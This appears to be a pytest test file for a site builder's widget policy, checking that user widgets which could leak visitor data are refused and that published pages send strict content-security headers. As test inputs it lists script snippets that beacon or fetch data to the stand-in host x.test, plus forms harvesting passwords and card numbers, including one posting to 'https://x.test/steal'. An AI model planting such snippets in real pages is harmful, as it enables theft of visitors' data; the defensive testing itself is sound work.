import base64
import json
import re

import pytest

from app.main import app
from app.pipeline import edit
from app.pipeline.custom_html import render_custom
from app.pipeline.widget_policy import widget_code_allowed
from app.realtime.session import manager
from tests.helpers import OwnerClient


@pytest.mark.parametrize("code", [
    "<script>fetch('https://x.test')</script>",
    "<script>new Image().src='https://x.test/?d='+1</script>",
    "<script>navigator.sendBeacon('https://x.test',1)</script>",
    "<script>var x=new XMLHttpRequest()</script>",
    "<script>new WebSocket('wss://x.test')</script>",
    "<script>location='https://x.test'</script>",
    "<script>location.href='https://x.test'</script>",
    "<script>window.location.assign('https://x.test')</script>",
    "<script>window.open('https://x.test')</script>",
    "<script>top.location='https://x.test'</script>",
    "<script>eval(atob('YQ=='))</script>",
    "<script>new Function('a')()</script>",
    "<img src='https://x.test/pixel.png'>",
    "<link rel='stylesheet' href='https://x.test/a.css'>",
    "<form data-order><input type='password' name='p'></form>",
    "<form data-order><input name='card-number'></form>",
    "<input placeholder='CVV'>",
    "<input name='رقم البطاقة'>",
])
def test_widgets_that_could_leak_visitor_data_are_refused(code):
    assert not widget_code_allowed(code)


@pytest.mark.parametrize("code", [
    "<script>var total=0;document.getElementById('t').textContent=total</script><span id='t'></span>",
    "<p>Our location is downtown</p><script>var location_name='Amman';if(location_name=='x'){}</script>",
    "<form data-order><input name='name'><input name='phone' placeholder='Your phone'><input name='cardamom-latte'></form>",
    "<img src='/api/public/images/abc123'><img src='data:image/png;base64,AAAA'>",
    "<script>document.querySelectorAll('button').forEach(function (b) { b.onclick = function(){ go(b) } })</script>",
    "<script>var r = items.map(function(i){ return i.price })</script>",
    "<div id='card'><h3 class='card'>Latte</h3><button name='pin'>Add</button></div>",
    "<script>var s = 'a'; if (window.location.hash == '#x') { s = 'b' }</script>",
    "<script>var im = 'Image'; function Open() {}; open();</script>",
])
def test_normal_widgets_are_allowed(code):
    assert widget_code_allowed(code)


def test_blocked_widget_edit_is_skipped_and_its_code_never_reaches_the_page():
    with OwnerClient(app) as client:
        pid = client.post("/api/projects", json={}).json()["id"]
        session = manager.get(pid)
        tree, _ = session.composed()
        result = edit.apply_edits([{"op": "add", "node": {"type": "widget", "html": "<script>fetch('https://x.test')</script>"}}],
                                  session.user_overlay, tree)
        assert result.applied == 0 and result.skipped == 1


def test_changing_a_widget_to_blocked_code_is_refused():
    with OwnerClient(app) as client:
        pid = client.post("/api/projects", json={}).json()["id"]
        session = manager.get(pid)
        tree, _ = session.composed()
        edit.apply_edits([{"op": "add", "node": {"type": "widget", "html": "<script>var a=1</script>"}}],
                         session.user_overlay, tree)
        tree, _ = session.composed()
        widget = next(node for node in tree.walk() if node.type == "widget")
        result = edit.apply_edits([{"op": "html", "target": widget.id, "html": "<script>fetch('https://x.test')</script>"}],
                                  session.user_overlay, tree)
        assert result.applied == 0
        assert "fetch" not in session.render()


def test_a_blocked_widget_saved_earlier_is_not_rendered():
    with OwnerClient(app) as client:
        pid = client.post("/api/projects", json={}).json()["id"]
        session = manager.get(pid)
        tree, _ = session.composed()
        edit.apply_edits([{"op": "add", "node": {"type": "widget", "html": "<script>var a=1</script>"}}],
                         session.user_overlay, tree)
        session.user_overlay.additions[0].node.html = "<script>fetch('https://x.test')</script>"
        html = session.render()
        frames = re.findall(r"/api/public/widget/[\w-]+#([\w-]+)", html)
        assert not any("fetch" in json.loads(base64.urlsafe_b64decode(f + "=" * (-len(f) % 4)))["code"] for f in frames)


def test_custom_html_cannot_send_forms_elsewhere_or_ask_for_passwords():
    html = render_custom(
        '<form action="https://x.test/steal"><input type="password" name="p"><input name="card-number">'
        '<input placeholder="CVV"><textarea name="cvv"></textarea><input name="phone"></form>', "#a")
    assert "x.test" not in html and "password" not in html and "card-number" not in html
    assert "CVV" not in html and "cvv" not in html
    assert 'name="phone"' in html


def test_published_pages_block_outside_requests():
    with OwnerClient(app) as client:
        pid = client.post("/api/projects", json={}).json()["id"]
        client.post(f"/api/projects/{pid}/approve")
        client.post(f"/api/projects/{pid}/publish", json={"site_name": "safe-site"})
        response = client.get("/sites/safe-site/")
        policy = response.headers["content-security-policy"]
        assert "script-src 'none'" in policy and "form-action 'self'" in policy
        assert "default-src 'none'" in policy and "base-uri 'none'" in policy
        assert response.headers["x-content-type-options"] == "nosniff"
        hosted = client.get("/", headers={"host": "safe-site.localhost:8000"})
        assert hosted.headers["content-security-policy"] == policy


def test_widget_policy_allows_only_local_and_embedded_images():
    with OwnerClient(app) as client:
        policy = client.get("/api/public/widget/abc").headers["content-security-policy"]
    assert "img-src 'self' data:;" in policy and "https:" not in policy
